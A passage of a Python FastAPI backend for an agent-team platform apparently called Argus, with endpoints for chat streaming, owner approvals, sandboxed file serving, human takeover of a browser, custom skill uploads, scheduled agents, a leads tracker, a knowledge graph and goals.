                    q.put(ev)
                elif t == "error":
                    turn["error"] = ev["text"]
                    if limits.is_limit(ev["text"]):
                        rest = limits.hit(model, ev["text"])
                        turn["error"] = f"{brain_name(model)}: {limits.friendly(rest)}. Your team's work is saved and continues then."
                    q.put({**ev, "text": turn["error"]})
            if not turn.get("error") and limits.is_notice(turn["content"]):
                rest = limits.hit(model, turn["content"])
                turn["error"] = f"{brain_name(model)}: {limits.friendly(rest)}. Your team's work is saved and continues then."
                q.put({"type": "error", "text": turn["error"]})
        except Exception as e:
            turn["error"] = f"{type(e).__name__}: {security.redact(str(e))}"
            q.put({"type": "error", "text": turn["error"]})
        finally:
            conv["messages"] = agent.messages
            conv["tainted"] = agent.tainted
            conv["claude_session"] = agent.claude_session
            conv["model"] = model
            conv["display"] = conv.get("display", []) + [user_turn, turn]
            _save_conv(conv)
            RUNS.pop(conv["id"], None)
            q.put({"type": "done", "id": conv["id"]})

    threading.Thread(target=worker, daemon=True).start()

    async def stream():
        while True:
            ev = await asyncio.to_thread(q.get)
            yield json.dumps(ev) + "\n"
            if ev["type"] == "done":
                break

    return StreamingResponse(stream(), media_type="application/x-ndjson")


def brain_name(model: str) -> str:
    return {"claude-code": "Claude", "chatgpt": "ChatGPT"}.get(model.split("/", 1)[0], model)


@app.post("/api/approve")
async def approve(request: Request):
    body = await request.json()
    item = PENDING.get(str(body.get("id", "")))
    if not item or item.get("user", "owner") != _mine(request):
        return {"error": "That request already expired."}
    item["allow"] = bool(body.get("allow"))
    item["event"].set()
    return {"ok": True}


@app.post("/api/stop")
async def stop(request: Request):
    cid = str((await request.json()).get("conversation_id", ""))
    if cid in RUNS:
        RUNS[cid]["stop"] = True
    for item in PENDING.values():
        if item["conv"] == cid:
            item["event"].set()
    return {"ok": True}


# --------------------------------------------------------------------------- uploads & images

SAFE_NAME = re.compile(r"[^A-Za-z0-9._ -]")


@app.post("/api/upload")
async def upload(file: UploadFile = File(...)):
    name = SAFE_NAME.sub("_", Path(file.filename or "file").name)[:120] or "file"
    data = await file.read(50_000_001)
    if len(data) > 50_000_000:
        return JSONResponse({"error": "File too large (50 MB max)."}, status_code=413)
    try:
        security._deny_check(str(UPLOADS / name), name)
    except security.SecurityError as e:
        return JSONResponse({"error": str(e)}, status_code=400)
    dest = UPLOADS / f"{uuid.uuid4().hex[:8]}-{name}"
    dest.write_bytes(data)
    os.chmod(dest, 0o600)
    return {"path": str(dest), "name": name, "size": len(data)}


@app.get("/api/files/{name}")
def output_file(name: str):
    """Documents agents made for you (make_pdf), from your output folder only."""
    p = documents.file_path(name)
    if not p:
        return JSONResponse({"error": "not found"}, status_code=404)
    resp = FileResponse(p, filename=p.name, content_disposition_type="inline" if p.suffix in (".pdf", ".png", ".jpg", ".jpeg", ".gif", ".webp") else "attachment")
    if p.suffix.lower() in (".html", ".htm", ".svg", ".xml"):  # agent-made pages must never run as this app
        resp.headers["Content-Security-Policy"] = "sandbox; default-src 'none'"
    return resp


# --------------------------------------------------------------------------- browser (BIP): watch, pause, take over

def _bip(autostart: bool = False):
    from ..bip.client import BIP

    return BIP(agent="owner", autostart=autostart)


@app.get("/api/browser")
def browser_overview():
    from ..bip.engine import BipError

    bip = _bip()
    conn = bip._read()
    if not (conn and bip._alive(conn)):
        return {"running": False, "sessions": [], "metrics": None, "profiles": []}
    try:
        return {"running": True, "sessions": bip.sessions(), "metrics": bip.metrics(), "profiles": bip.profiles(),
                "usage": bip.usage(14)}
    except BipError as e:
        return {"running": False, "error": str(e), "sessions": []}


@app.post("/api/browser/new")
async def browser_new(request: Request):
    from ..bip.engine import BipError

    body = await request.json()
    url = str(body.get("url") or "").strip()
    try:
        bip = _bip(autostart=True)
        s = await asyncio.to_thread(bip.create, task=str(body.get("task") or "opened by you")[:120],
                                    profile=str(body.get("profile") or "default"))
        await asyncio.to_thread(bip.take_over, s["id"])
        if url:
            await asyncio.to_thread(bip.human_input, s["id"], type="open", url=url if "://" in url else "https://" + url)
        return await asyncio.to_thread(bip.session, s["id"])
    except BipError as e:
        return JSONResponse({"error": str(e)}, status_code=409)


@app.get("/api/browser/{sid}/frame")
def browser_frame(sid: str):
    from ..bip.engine import BipError

    if not re.fullmatch(r"[a-f0-9]{12}", sid):
        return JSONResponse({"error": "not found"}, status_code=404)
    try:
        data, info = _bip().frame(sid)
    except BipError as e:
        return JSONResponse({"error": str(e)}, status_code=404)
    headers = {"Cache-Control": "no-store", "X-Session": json.dumps(info, default=str)[:4000]}
    if data is None:
        return Response(status_code=204, headers=headers)
    return Response(data, media_type="image/jpeg", headers=headers)


@app.get("/api/browser/{sid}/events")
def browser_events(sid: str):
    from ..bip.engine import BipError

    if not re.fullmatch(r"[a-f0-9]{12}", sid):
        return JSONResponse({"error": "not found"}, status_code=404)
    try:
        return _bip().events(sid)[-300:]
    except BipError as e:
        return JSONResponse({"error": str(e)}, status_code=404)


@app.get("/api/browser/{sid}/frames/{name}")
def browser_frame_file(sid: str, name: str):
    if not (re.fullmatch(r"[a-f0-9]{12}", sid) and re.fullmatch(r"\d{4}\.jpg", name)):
        return JSONResponse({"error": "not found"}, status_code=404)
    data = _bip().frame_file(sid, name)
    return Response(data, media_type="image/jpeg") if data else JSONResponse({"error": "not found"}, status_code=404)


@app.post("/api/browser/{sid}/{op}")
async def browser_op(sid: str, op: str, request: Request):
    from ..bip.engine import BipError

    if not re.fullmatch(r"[a-f0-9]{12}", sid) or op not in ("pause", "takeover", "handback", "suspend", "resume",
                                                             "close", "replay", "input"):
        return JSONResponse({"error": "not found"}, status_code=404)
    try:
        body = await request.json() if op == "input" else {}
    except Exception:
        body = {}
    bip = _bip(autostart=op == "replay")
    try:
        fn = {"pause": bip.pause, "takeover": bip.take_over, "handback": bip.hand_back, "suspend": bip.suspend,
              "resume": bip.resume, "close": bip.close, "replay": bip.replay}.get(op)
        if op == "input":
            return await asyncio.to_thread(lambda: bip.human_input(sid, **{k: v for k, v in body.items() if k in
                                                                            ("type", "x", "y", "dy", "key", "text", "url")}))
        return await asyncio.to_thread(fn, sid)
    except BipError as e:
        return JSONResponse({"error": str(e)}, status_code=409)


@app.delete("/api/browser/profiles/{name}")
def browser_forget_profile(name: str):
    if not re.fullmatch(r"[a-z0-9_-]{1,40}", name):
        return JSONResponse({"error": "bad name"}, status_code=400)
    return _bip(autostart=True).forget_profile(name)


@app.get("/api/images/{name}")
def image(name: str):
    p = (IMAGES / name).resolve()
    if IMAGES.resolve() not in p.parents or not p.is_file() or p.suffix.lower() not in (".png", ".jpg", ".jpeg", ".webp"):
        return JSONResponse({"error": "not found"}, status_code=404)
    return FileResponse(p)


# --------------------------------------------------------------------------- personal: profile, memory, notes, feedback

@app.get("/api/profile")
def get_profile():
    return skills.personal().profile()


@app.post("/api/profile")
async def set_profile(request: Request):
    body = await request.json()
    for k, v in body.items():
        if re.fullmatch(r"[a-z_]{1,40}", str(k)) and isinstance(v, str) and not security.find_secret(v):
            skills.personal().set_profile(k, v[:1000])
    return skills.personal().profile()


@app.get("/api/memories")
def memories():
    return list(reversed(skills.personal().memories()))


@app.post("/api/memories")
async def add_memory(request: Request):
    fact = str((await request.json()).get("fact", "")).strip()[:500]
    if not fact or security.find_secret(fact):
        return JSONResponse({"error": "Empty or looks like a secret."}, status_code=400)
    return {"id": skills.personal().add_memory(fact, source="you")}


@app.delete("/api/memories/{mid}")
def delete_memory(mid: int):
    return {"ok": skills.personal().delete_memory(mid)}


@app.get("/api/notes")
def notes():
    return [{"source": s, "name": Path(s).name.split("-", 1)[-1] if str(UPLOADS) in s else Path(s).name, "passages": n}
            for s, n in skills.personal().kb_sources().items()]


@app.post("/api/notes")
async def learn(file: UploadFile = File(...)):
    up = await upload(file)
    if isinstance(up, JSONResponse):
        return up
    text = await asyncio.to_thread(skills.read_file, up["path"], 2_000_000)
    if text.startswith(("read_file failed", "read_file blocked")):
        return JSONResponse({"error": text}, status_code=400)
    n = skills.personal().kb_add(up["path"], security.redact(text))
    return {"name": up["name"], "passages": n}


# --------------------------------------------------------------------------- agent skills

def _skill_view(s: dict) -> dict:
    return {**{k: s[k] for k in ("name", "description", "source", "license", "enabled")}, "custom": s["source"] == "custom"}


@app.post("/api/skills")
async def skills_write(request: Request):
    """Add your own skill: written here (name, description, instructions) or a pasted SKILL.md."""
    body = await request.json()
    try:
        if body.get("skill_md"):
            md = str(body["skill_md"])[:agentskills.MAX_SKILL_BYTES]
            name = "skill"
        else:
            name = str(body.get("name") or "").strip().lower()
            desc = " ".join(str(body.get("description") or "").split())[:1024]
            text = str(body.get("instructions") or "").strip()
            if not text:
                raise ValueError("write the skill's instructions")
            md = f"---\nname: {name}\ndescription: {json.dumps(desc)}\n---\n\n{text}\n"
        s = await asyncio.to_thread(agentskills.add_custom, name, {"SKILL.md": md.encode()})
    except ValueError as e:
        return _bad(e)
    return _skill_view(s)


@app.get("/api/skills")
def skills_list():
    return {"skills": [_skill_view(s) for s in agentskills.catalog(include_disabled=True)], "status": agentskills.status()}


@app.post("/api/skills/sync")
async def skills_sync(request: Request):
    body = await request.json()
    try:
        commit = await asyncio.to_thread(agentskills.latest_commit) if body.get("latest") else agentskills.PIN
        return await asyncio.to_thread(agentskills.sync, commit)
    except Exception as e:
        return _bad(e)


@app.post("/api/skills/upload")
async def skills_upload(file: UploadFile = File(...)):
    import io
    import zipfile

    data = await file.read(agentskills.MAX_SKILL_BYTES + 1)
    if len(data) > agentskills.MAX_SKILL_BYTES:
        return _bad(ValueError("that file is larger than 12 MB"))
    name = Path(file.filename or "skill").stem
    try:
        if (file.filename or "").lower().endswith(".zip"):
            files, total = {}, 0
            with zipfile.ZipFile(io.BytesIO(data)) as z:
                infos = [i for i in z.infolist() if not i.is_dir()]
                if len(infos) > 500:
                    raise ValueError("too many files in that zip")
                roots = {i.filename.split("/")[0] for i in infos}
                strip = len(roots) == 1 and all("/" in i.filename for i in infos)  # a zip of one folder
                for i in infos:
                    if (i.external_attr >> 16) & 0o170000 == 0o120000:
                        raise ValueError("symlinks aren't allowed in a skill")
                    total += i.file_size
                    if total > agentskills.MAX_SKILL_BYTES:
                        raise ValueError("that skill unpacks to more than 12 MB")
                    rel = i.filename.split("/", 1)[1] if strip else i.filename
                    if ".." in Path(rel).parts or rel.startswith("/"):
                        raise ValueError(f"bad file path in the zip: {rel!r}")
                    if rel.startswith("__MACOSX") or "/." in "/" + rel:
                        continue  # Finder clutter and hidden files
                    files[rel] = z.read(i)
                if strip:
                    name = roots.pop()
        else:
            files = {"SKILL.md": data}
        s = agentskills.add_custom(name, files)
    except (ValueError, zipfile.BadZipFile) as e:
        return _bad(e)
    return _skill_view(s)


@app.post("/api/skills/{name}")
async def skills_toggle(name: str, request: Request):
    body = await request.json()
    agentskills.set_enabled(name, bool(body.get("enabled")))
    return {"ok": True}


@app.delete("/api/skills/{name}")
def skills_delete(name: str):
    return {"ok": agentskills.remove_custom(name)}


@app.delete("/api/notes")
def unlearn(source: str):
    return {"removed": skills.personal().kb_remove(source)}


@app.post("/api/feedback")
async def feedback(request: Request):
    body = await request.json()
    skills.personal().add_feedback(bool(body.get("good")), str(body.get("text", ""))[:2000], str(body.get("note", ""))[:500])
    return {"ok": True}


# --------------------------------------------------------------------------- team

def _bad(e: Exception, code: int = 400):
    return JSONResponse({"error": security.redact(str(e))[:300]}, status_code=code)


@app.get("/api/team")
def team_overview():
    s = team.status()
    pending = [i for i in business.outbox() if i["status"] == "pending"]
    queued = [t for t in business.tasks() if t["status"] in ("queued", "running")]
    all_runs = skills.store().get("team_runs", []) or []
    agents = []
    for a in team.roster():
        last = next((r for r in reversed(all_runs) if r["agent"] == a["id"]), None)
        try:
            nxt = team.next_run(a["schedule"]) if a["enabled"] else None
        except ValueError:
            nxt = None
        agents.append({**{k: a[k] for k in ("id", "title", "dept", "icon", "schedule", "enabled", "autonomy", "brain",
                                            "mission", "routine", "tools", "requires", "team", "custom")},
                       "unmet": team.unmet(a), "next_run": nxt.isoformat(timespec="minutes") if nxt else None,
                       "pending": sum(1 for i in pending if i["agent"] == a["id"]),
                       "queued": sum(1 for t in queued if t["agent"] == a["id"] and t["status"] == "queued"),
                       "working": bool(s["current"] and s["current"].get("agent") == a["id"]) or
                                  any(t["agent"] == a["id"] and t["status"] == "running" for t in queued),
                       "last": {k: last.get(k) for k in ("id", "status", "started", "finished", "kind")} |
                               {"summary": (last.get("report") or last.get("error") or "")[:240]} if last else None})
    leads = business.leads()
    return {"status": s, "settings": team.settings(), "agents": agents, "schedule_presets": team.SCHEDULE_PRESETS,
            "tools": sorted(n for n in skills.SKILLS if n not in ("run_shell", "remember", "forget", "update_profile")),
            "counts": {"pending": len(pending), "runs_today": team.runs_today(), "queued": len(queued),
                       "leads": len(leads), "open_deals": sum(1 for x in leads if x["status"] in ("replied", "meeting", "proposal")),
                       "won": sum(1 for x in leads if x["status"] == "won")},
            "setup": {"company": bool(business.company().get("name")), "email": business.mail_ready(),
                      "sites": bool(business.monitor_urls()), "connectors": connectors.setup_state()},
            "uptime": skills.store().get("uptime", {}) or {}, "teams": team.teams(), "limits": limits.status(),
            "unread": reports.unread(), "icons": team.ICONS,
            "waiting": sum(1 for t in business.tasks() if t["status"] == "queued" and t.get("not_before"))}


@app.get("/api/pulse")
def pulse():
    """Cheap poll for the sidebar: approvals waiting and whether the team is working."""
    s = team.status()
    return {"pending": sum(1 for i in business.outbox() if i["status"] == "pending"), "running": s["running"],
            "current": (s["current"] or {}).get("agent"), "unread": sum(reports.unread().values()),
            "resting": bool(limits.status())}


@app.get("/api/team/mates")
def team_mates():
    """The sidebar's teammate list: who they are, unread replies, who is working."""
    s = team.status()
    unread = reports.unread()
    running = {t["agent"] for t in business.tasks() if t["status"] == "running"}
    if s["current"]:
        running.add(s["current"].get("agent"))
    names = {t["id"]: t["name"] for t in team.teams()}
    return [{"id": a["id"], "title": a["title"], "icon": a["icon"], "dept": a["dept"], "team": a["team"],
             "team_name": names.get(a["team"], ""), "enabled": a["enabled"], "unread": unread.get(a["id"], 0),
             "working": a["id"] in running} for a in team.roster()]


@app.post("/api/team/settings")
async def team_settings(request: Request):
    try:
        return team.save_settings(await request.json())
    except (ValueError, TypeError) as e:
        return _bad(e)


@app.post("/api/team/agents/{agent_id}")
async def team_agent(agent_id: str, request: Request):
    try:
        return team.save_agent(agent_id, await request.json())
    except KeyError:
        return _bad(Exception("no such agent"), 404)
    except (ValueError, TypeError, business.BusinessError) as e:
        return _bad(e)


@app.post("/api/team/agents/{agent_id}/run")
async def team_run(agent_id: str, request: Request):
    body = await request.json()
    try:
        agent = team.get_agent(agent_id)
    except KeyError:
        return _bad(Exception("no such agent"), 404)
    typed = str(body.get("task") or "").strip()[:8000]
    text = typed or f"Do your routine now: {agent['routine']}"
    try:
        t = business.queue_task(agent_id, business._clean(text, 8000), source="owner", thread=bool(typed))
    except business.BusinessError as e:
        return _bad(e)
    reports.post(agent_id, "owner", typed or "Run your routine now.", task_id=t["id"])
    team.kick()  # the daemon picks it up, or a one-off process runs it now
    return {"ok": True, "task": t["id"]}


@app.post("/api/team/agents")
async def team_agent_create(request: Request):
    try:
        return team.create_agent(await request.json())
    except (ValueError, TypeError, business.BusinessError) as e:
        return _bad(e)


@app.delete("/api/team/agents/{agent_id}")
def team_agent_delete(agent_id: str):
    try:
        team.delete_agent(agent_id)
    except ValueError as e:
        return _bad(e)
    return {"ok": True}


@app.get("/api/team/agents/{agent_id}/thread")
def team_thread(agent_id: str, before: str = ""):
    try:
        team.get_agent(agent_id)
        msgs = reports.thread(agent_id, 60, before)
    except (KeyError, ValueError):
        return _bad(Exception("no such agent"), 404)
    queued = [{"id": t["id"], "status": t["status"], "text": t["text"][:300], "not_before": t.get("not_before")}
              for t in business.tasks() if t["agent"] == agent_id and t["status"] in ("queued", "running")]
    pending = [i for i in business.outbox() if i["agent"] == agent_id and i["status"] in ("pending", "working")]
    return {"messages": msgs, "tasks": queued, "pending": pending, "more": len(msgs) == 60}


@app.post("/api/team/agents/{agent_id}/thread")
async def team_thread_post(agent_id: str, request: Request):
    body = await request.json()
    try:
        team.get_agent(agent_id)
    except KeyError:
        return _bad(Exception("no such agent"), 404)
    text = str(body.get("text") or "").strip()[:8000]
    if not text:
        return _bad(ValueError("empty message"))
    me = _me(request)
    guest = me.get("id", "owner") != "owner"
    try:
        t = business.queue_task(agent_id, business._clean(text, 8000), source="member" if guest else "owner", thread=True,
                                extra={"by": me.get("name")} if guest else None)
    except business.BusinessError as e:
        return _bad(e)
    msg = reports.post(agent_id, "owner", text, task_id=t["id"], **({"by": me.get("name")} if guest else {}))
    reports.mark_read(agent_id)
    team.kick()
    return {"ok": True, "message": msg, "task": t["id"]}


@app.post("/api/team/agents/{agent_id}/read")
def team_thread_read(agent_id: str):
    try:
        reports.mark_read(agent_id)
    except ValueError:
        return _bad(Exception("no such agent"), 404)
    return {"ok": True}


@app.get("/api/teams/templates")
def teams_templates():
    return {k: {"name": v["name"], "goal": v["goal"], "icon": v["icon"],
                "members": [{x: m.get(x) for x in ("title", "dept", "icon", "schedule", "mission", "tools")} for m in v["members"]]}
            for k, v in team.TEMPLATES.items()}


@app.post("/api/teams/design")
async def teams_design(request: Request):
    body = await request.json()
    try:
        return await asyncio.to_thread(team.design_team, str(body.get("goal") or ""))
    except (ValueError, business.BusinessError) as e:
        return _bad(e)


@app.post("/api/teams")
async def teams_create(request: Request):
    body = await request.json()
    try:
        if body.get("template"):
            tpl = team.TEMPLATES.get(body["template"])
            if not tpl:
                return _bad(ValueError("no such template"))
            return team.create_team(tpl["name"], tpl["goal"], tpl["members"], tpl["icon"])
        return team.create_team(str(body.get("name") or ""), str(body.get("goal") or ""), body.get("members") or [],
                                str(body.get("icon") or "users"))
    except (ValueError, TypeError, business.BusinessError) as e:
        return _bad(e)


@app.delete("/api/teams/{team_id}")
def teams_delete(team_id: str):
    try:
        team.delete_team(team_id)
    except ValueError as e:
        return _bad(e)
    return {"ok": True}


@app.post("/api/team/limits/clear")
def team_limits_clear():
    limits.clear()

    def upd(q):
        for t in q.get("items", []):
            if t["status"] == "queued":
                t.pop("not_before", None)

    skills.store().update("team_tasks", upd, {})
    team.kick()
    return {"ok": True}


@app.post("/api/team/start")
def team_start():
    return {"ok": True, "pid": team.start_background()}


@app.post("/api/team/stop")
def team_stop():
    return {"ok": team.stop_background()}


@app.post("/api/team/service")
async def team_service(request: Request):
    body = await request.json()
    try:
        if body.get("install"):
            team.install_service(keep_awake=bool(body.get("keep_awake", True)))
        else:
            team.uninstall_service()
    except RuntimeError as e:
        return _bad(e)
    return {"ok": True, "service": team.service_installed()}


RUN_FIELDS = ("id", "agent", "kind", "status", "started", "finished", "model", "tainted", "error", "report", "steps", "outbox", "files")


@app.get("/api/team/runs")
def team_runs(agent: str = "", limit: int = 40, q: str = "", status: str = "", before: str = ""):
    """One page of the run history (kept forever), newest first. Running runs come first on the first page."""
    page = reports.page(agent, status, q, before, max(1, min(limit, 100)))
    items = page["items"]
    if not before and not q and not status:
        live = [r for r in team.runs(agent or None, 20) if r.get("status") == "running"]
        items = live + [r for r in items if r["id"] not in {x["id"] for x in live}]
    return {"items": [{k: r.get(k) for k in RUN_FIELDS} for r in items], "next": page["next"],
            "days": reports.day_counts(14) if not before else []}


def _first_line(text: str, n: int = 140) -> str:
    line = next((l.strip(" #*-") for l in (text or "").splitlines() if l.strip(" #*-")), "")
    return line[:n] + ("…" if len(line) > n else "")


def _summary(text: str, n: int = 260) -> str:
    from argus.drive import _VERDICT

    m = _VERDICT.match(text or "")
    if m:  # a goal-step review starts with APPROVE or REVISE on its own line
        text = ("Approved. " if m.group(1) == "APPROVE" else "Changes asked. ") + text[m.end():]
    flat = re.sub(r"[#*_`>]+", "", re.sub(r"\[([^\]]*)\]\([^)]*\)", r"\1", text or ""))
    flat = " ".join(flat.split())
    return flat[:n] + ("…" if len(flat) > n else "")


_GOAL_STEP = re.compile(r"goal #(\d+): (.+?)\)\.?\n.*?Your step \(step (\d+) of (\d+)\): (.+?)(?:\n|$)", re.S)
_GOAL_REVIEW = re.compile(r"^Review a teammate's work on one step of a goal \(goal #(\d+): (.+?)\)\..*?The step: (.+?)(?:\n|$)", re.S)
_REDO = re.compile(r"^The owner rejected your \w+ #\d+ \((.+?)\)(?: with this feedback: (.+?))?\.?(?:\s*Learn from it|$)", re.S)
_RECIPE_STEP = re.compile(r'^This is step (\d+) of (\d+) of the recipe "(.+?)".*?\nYour part: (.+?)(?:\n|$)', re.S)


def _task_title(text: str) -> tuple[str, str]:
    """A card's title and summary. Goal and recipe steps show the step, not the instructions wrapped around it."""
    if m := _GOAL_REVIEW.search(text or ""):
        return _first_line("Review: " + m[3]), f"Goal: {m[2]}"
    if (text or "").startswith("You are working on one step") and (m := _GOAL_STEP.search(text)):
        return _first_line(m[5]), f"Goal: {m[2]} · step {m[3]} of {m[4]}"
    if m := _REDO.search(text or ""):
        return _first_line("Redo: " + m[1]), (f"Your feedback: {_summary(m[2], 180)}" if m[2] else "You rejected the first version.")
    if m := _RECIPE_STEP.search(text or ""):
        return _first_line(m[4]), f"Recipe: {m[3]} · step {m[1]} of {m[2]}"
    return _first_line(text), _summary(text, 200)


@app.get("/api/board")
def board(project: str = "", q: str = "", limit: int = 60):
    """The Board: what's queued, being worked on, waiting for you, and finished. Projects are your teams."""
    agents = {a["id"]: a for a in team.roster()}
    projects = team.teams()
    proj_of = lambda agent_id: (agents.get(agent_id) or {}).get("team") or "company"
    keep = lambda agent_id: not project or proj_of(agent_id) == project
    words = [w for w in q.lower().split() if w]
    match = lambda *texts: all(any(w in (t or "").lower() for t in texts) for w in words)

    def who(agent_id: str) -> dict:
        a = agents.get(agent_id) or {}
        return {"agent": agent_id, "agent_title": a.get("title") or agent_id, "icon": a.get("icon"), "dept": a.get("dept"),
                "project": proj_of(agent_id)}

    tasks = {t["id"]: t for t in business.tasks()}
    todo = [{"id": f"t{t['id']}", "kind": "task", "title": _task_title(t["text"])[0], "summary": _task_title(t["text"])[1],
             "when": t.get("not_before") or t["created"], "status": "queued", "source": t["source"], **who(t["agent"])}
            for t in tasks.values() if t["status"] == "queued" and keep(t["agent"]) and match(t["text"])]
    live = [r for r in team.runs(None, 20) if r.get("status") == "running"]
    working = [{"id": r["id"], "kind": "run", "title": _task_title((tasks.get(r.get("task_id")) or {}).get("text", ""))[0] or
                f"{(agents.get(r['agent']) or {}).get('title', r['agent'])}: scheduled run", "summary": "",
                "when": r["started"], "status": "running", **who(r["agent"])} for r in live if keep(r["agent"])]
    needs = [{"id": f"o{i['id']}", "kind": "approval", "title": i["title"], "summary": "",
              "when": i["created"], "status": "pending", "approval_kind": i["kind"], "tainted": i.get("tainted"), **who(i["agent"])}
             for i in business.outbox() if i["status"] == "pending" and keep(i["agent"]) and match(i["title"])]

    done, before = [], ""
    while len(done) < limit:  # finished runs, newest first, skipping the ones filtered out
        page = reports.page("", "", q, before, 100)
        for r in page["items"]:
            if r.get("status") in ("running", "skipped") or not keep(r["agent"]):
                continue
            task = tasks.get(r.get("task_id")) or {}
            title = _task_title(task.get("text", ""))[0] or (f"Scheduled run · {(agents.get(r['agent']) or {}).get('schedule', '')}".strip(" ·")
                                                          if r.get("kind") == "scheduled" else _first_line(r.get("report", "")))
            done.append({"id": r["id"], "kind": "run", "title": title or "Run", "summary": _summary(r.get("report") or r.get("error") or ""),
                         "when": r.get("finished") or r["started"], "status": "ok" if r.get("status") == "ok" else "failed",
                         "files": r.get("files") or [], "drafts": len(r.get("outbox") or []), **who(r["agent"])})
            if len(done) >= limit:
                break
        if not page["next"]:
            break
        before = page["next"]

    from argus import goals as _goals

    for c in _goals.board_cards():  # goals sit on the Board too, in the column of what they're doing now
        if (not project or c.get("team") == project or (project == "company" and not c.get("team"))) and match(c["title"], c["summary"]):
            c["project"] = c.get("team") or "company"
            if c["col"] == "done":
                done.insert(0, c)
            else:
                {"todo": todo, "working": working, "needs": needs}[c["col"]].insert(0, c)

    counts = {}
    for c in done:
        counts[c["project"]] = counts.get(c["project"], 0) + 1
    return {"projects": [{"id": p["id"], "name": p["name"], "goal": p.get("goal", ""), "icon": p.get("icon"),
                          "done": counts.get(p["id"], 0)} for p in projects],
            "columns": {"todo": todo[:limit], "working": working, "needs": needs[:limit], "done": done}}


@app.get("/api/team/runs/{run_id}")
def team_run_get(run_id: str):
    r = reports.get(run_id)
    return {k: r.get(k) for k in RUN_FIELDS} if r else _bad(Exception("no such run"), 404)


@app.get("/api/outbox")
def outbox_list(status: str = "pending"):
    items = business.outbox()
    items = [i for i in items if (i["status"] in ("pending", "working")) == (status == "pending")]
    return list(reversed(items))[:200]


@app.post("/api/outbox/{item_id}/approve")
async def outbox_approve(item_id: int, request: Request):
    body = await request.json()
    security.AuditLog(st()).record("outbox_decision", item=item_id, decision="approve", by=_me(request).get("name"))
    try:
        return await asyncio.to_thread(business.approve, item_id, body.get("edits") or {})
    except Exception as e:
        return _bad(e)
    finally:
        team.kick()  # the agent's follow-up runs straight away


@app.post("/api/outbox/{item_id}/reject")
async def outbox_reject(item_id: int, request: Request):
    body = await request.json()
    security.AuditLog(st()).record("outbox_decision", item=item_id, decision="reject", by=_me(request).get("name"))
    try:
        return business.reject(item_id, str(body.get("note", ""))[:500])
    except Exception as e:
        return _bad(e)
    finally:
        team.kick()


@app.get("/api/leads")
def leads_list():
    return {"leads": list(reversed(business.leads())), "statuses": business.LEAD_STATUSES}


@app.post("/api/leads")
async def leads_add(request: Request):
    try:
        lead, created = business.add_lead(await request.json(), by="owner", tainted=False)
    except business.BusinessError as e:
        return _bad(e)
    return {**lead, "created_new": created}


@app.patch("/api/leads/{lead_id}")
async def leads_update(lead_id: int, request: Request):
    try:
        return business.update_lead(lead_id, await request.json(), by="owner")
    except (business.BusinessError, ValueError) as e:
        return _bad(e)


@app.delete("/api/leads/{lead_id}")
def leads_delete(lead_id: int):
    return {"ok": business.delete_lead(lead_id)}


# --------------------------------------------------------------------------- Personal Intelligence Graph

def _graph_err(e: Exception):
    return JSONResponse({"error": str(e)}, status_code=400)


@app.get("/api/graph")
async def graph_overview(q: str = "", type: str = "", sync: int = 0):
    from argus import graph

    if sync:
        await asyncio.to_thread(graph.sync)
    else:
        await asyncio.to_thread(graph.fresh)
    g = graph.load()
    return {"stats": graph.stats(g), "types": graph.TYPES, "relations": graph.RELATIONS,
            "nodes": graph.search(q[:200], type if type in graph.TYPES else "", 300, g)}


@app.get("/api/graph/node/{nid}")
def graph_node(nid: str):
    from argus import graph

    n = graph.about(nid[:40])
    if not n:
        return JSONResponse({"error": "not found"}, status_code=404)
    return {**n, "map": graph.neighbourhood(n["id"])}


@app.post("/api/graph/node")
async def graph_add(request: Request):
    from argus import graph

    b = await request.json()
    nid = graph.add(str(b.get("type") or "topic"), str(b.get("name") or ""), {}, graph.source("you", "page", "You added this"))
    if not nid:
        return _graph_err(graph.GraphError("give it a name (or it was deleted before)"))
    return graph.about(nid)


@app.patch("/api/graph/node/{nid}")
async def graph_edit(nid: str, request: Request):
    from argus import graph

    b = await request.json()
    try:
        props = b.get("props")
        return graph.edit(nid, b.get("name"), b.get("type"), b.get("aliases"), props if isinstance(props, dict) else None)
    except graph.GraphError as e:
        return _graph_err(e)


@app.delete("/api/graph/node/{nid}")
def graph_delete(nid: str):
    from argus import graph

    try:
        return {"ok": graph.delete(nid)}
    except graph.GraphError as e:
        return _graph_err(e)


@app.post("/api/graph/merge")
async def graph_merge(request: Request):
    from argus import graph

    b = await request.json()
    try:
        return graph.merge(str(b.get("keep")), str(b.get("drop")))
    except graph.GraphError as e:
        return _graph_err(e)


@app.post("/api/graph/link")
async def graph_link(request: Request):
    from argus import graph

    b = await request.json()
    g = graph.load()
    a, z = graph.resolve(g, str(b.get("src") or "")), graph.resolve(g, str(b.get("dst") or ""))
    if not z and b.get("dst"):
        z = graph.add(str(b.get("dst_type") or "topic"), str(b["dst"]), {}, graph.source("you", "page", "You added this"))
    eid = graph.link(a, str(b.get("rel") or "related_to"), z, graph.source("you", "page", "You linked this"), str(b.get("note") or ""))
    return {"ok": bool(eid), "id": eid} if eid else _graph_err(graph.GraphError("couldn't link those two"))


@app.delete("/api/graph/edge")
def graph_unlink(id: str):
    from argus import graph

    return {"ok": graph.unlink(id[:200])}


@app.post("/api/graph/learn")
async def graph_learn(request: Request):
    from argus import graph

    b = await request.json()
    try:
        if b.get("text"):
            return await asyncio.to_thread(graph.learn, str(b["text"])[:12000], graph.source("you", "paste", "Text you gave Argus", str(b["text"])[:300]))
        return await asyncio.to_thread(graph.learn_from_chats, 10)
    except graph.GraphError as e:
        return _graph_err(e)


# --------------------------------------------------------------------------- engine: goals, router, watches, evidence, skill factory

def _err(e: Exception, code: int = 400):
    return JSONResponse({"error": security.redact(str(e))[:500]}, status_code=code)


@app.get("/api/goals")
def goals_list():
    from argus import goals

    return {"goals": [goals.view(g["id"]) for g in goals.goals()][:100], "teams": [t["id"] for t in team.teams()]}


@app.post("/api/goals")
async def goals_create(request: Request):
    from argus import goals

    b = await request.json()
    steps = b.get("steps") if isinstance(b.get("steps"), list) else None
    try:
        g = goals.create(str(b.get("text") or ""), title=str(b.get("title") or ""), form_team=bool(b.get("form_team")),
                         review=bool(b.get("review")), budget=b.get("budget") if isinstance(b.get("budget"), dict) else None,
                         steps=steps, deadline=b.get("deadline") or None)
    except (goals.GoalError, ValueError) as e:
        return _err(e)
    if steps:
        goals.tick()
        team.kick()
    return goals.view(g["id"])


@app.get("/api/goals/{gid}")
def goals_get(gid: int):
    from argus import goals

    try:
        return goals.view(gid)
    except goals.GoalError as e:
        return _err(e, 404)


@app.post("/api/goals/{gid}/{action}")
async def goals_action(gid: int, action: str, request: Request):
    from argus import goals

    b = await request.json() if (await request.body()) else {}
    try:
        if action == "pause":
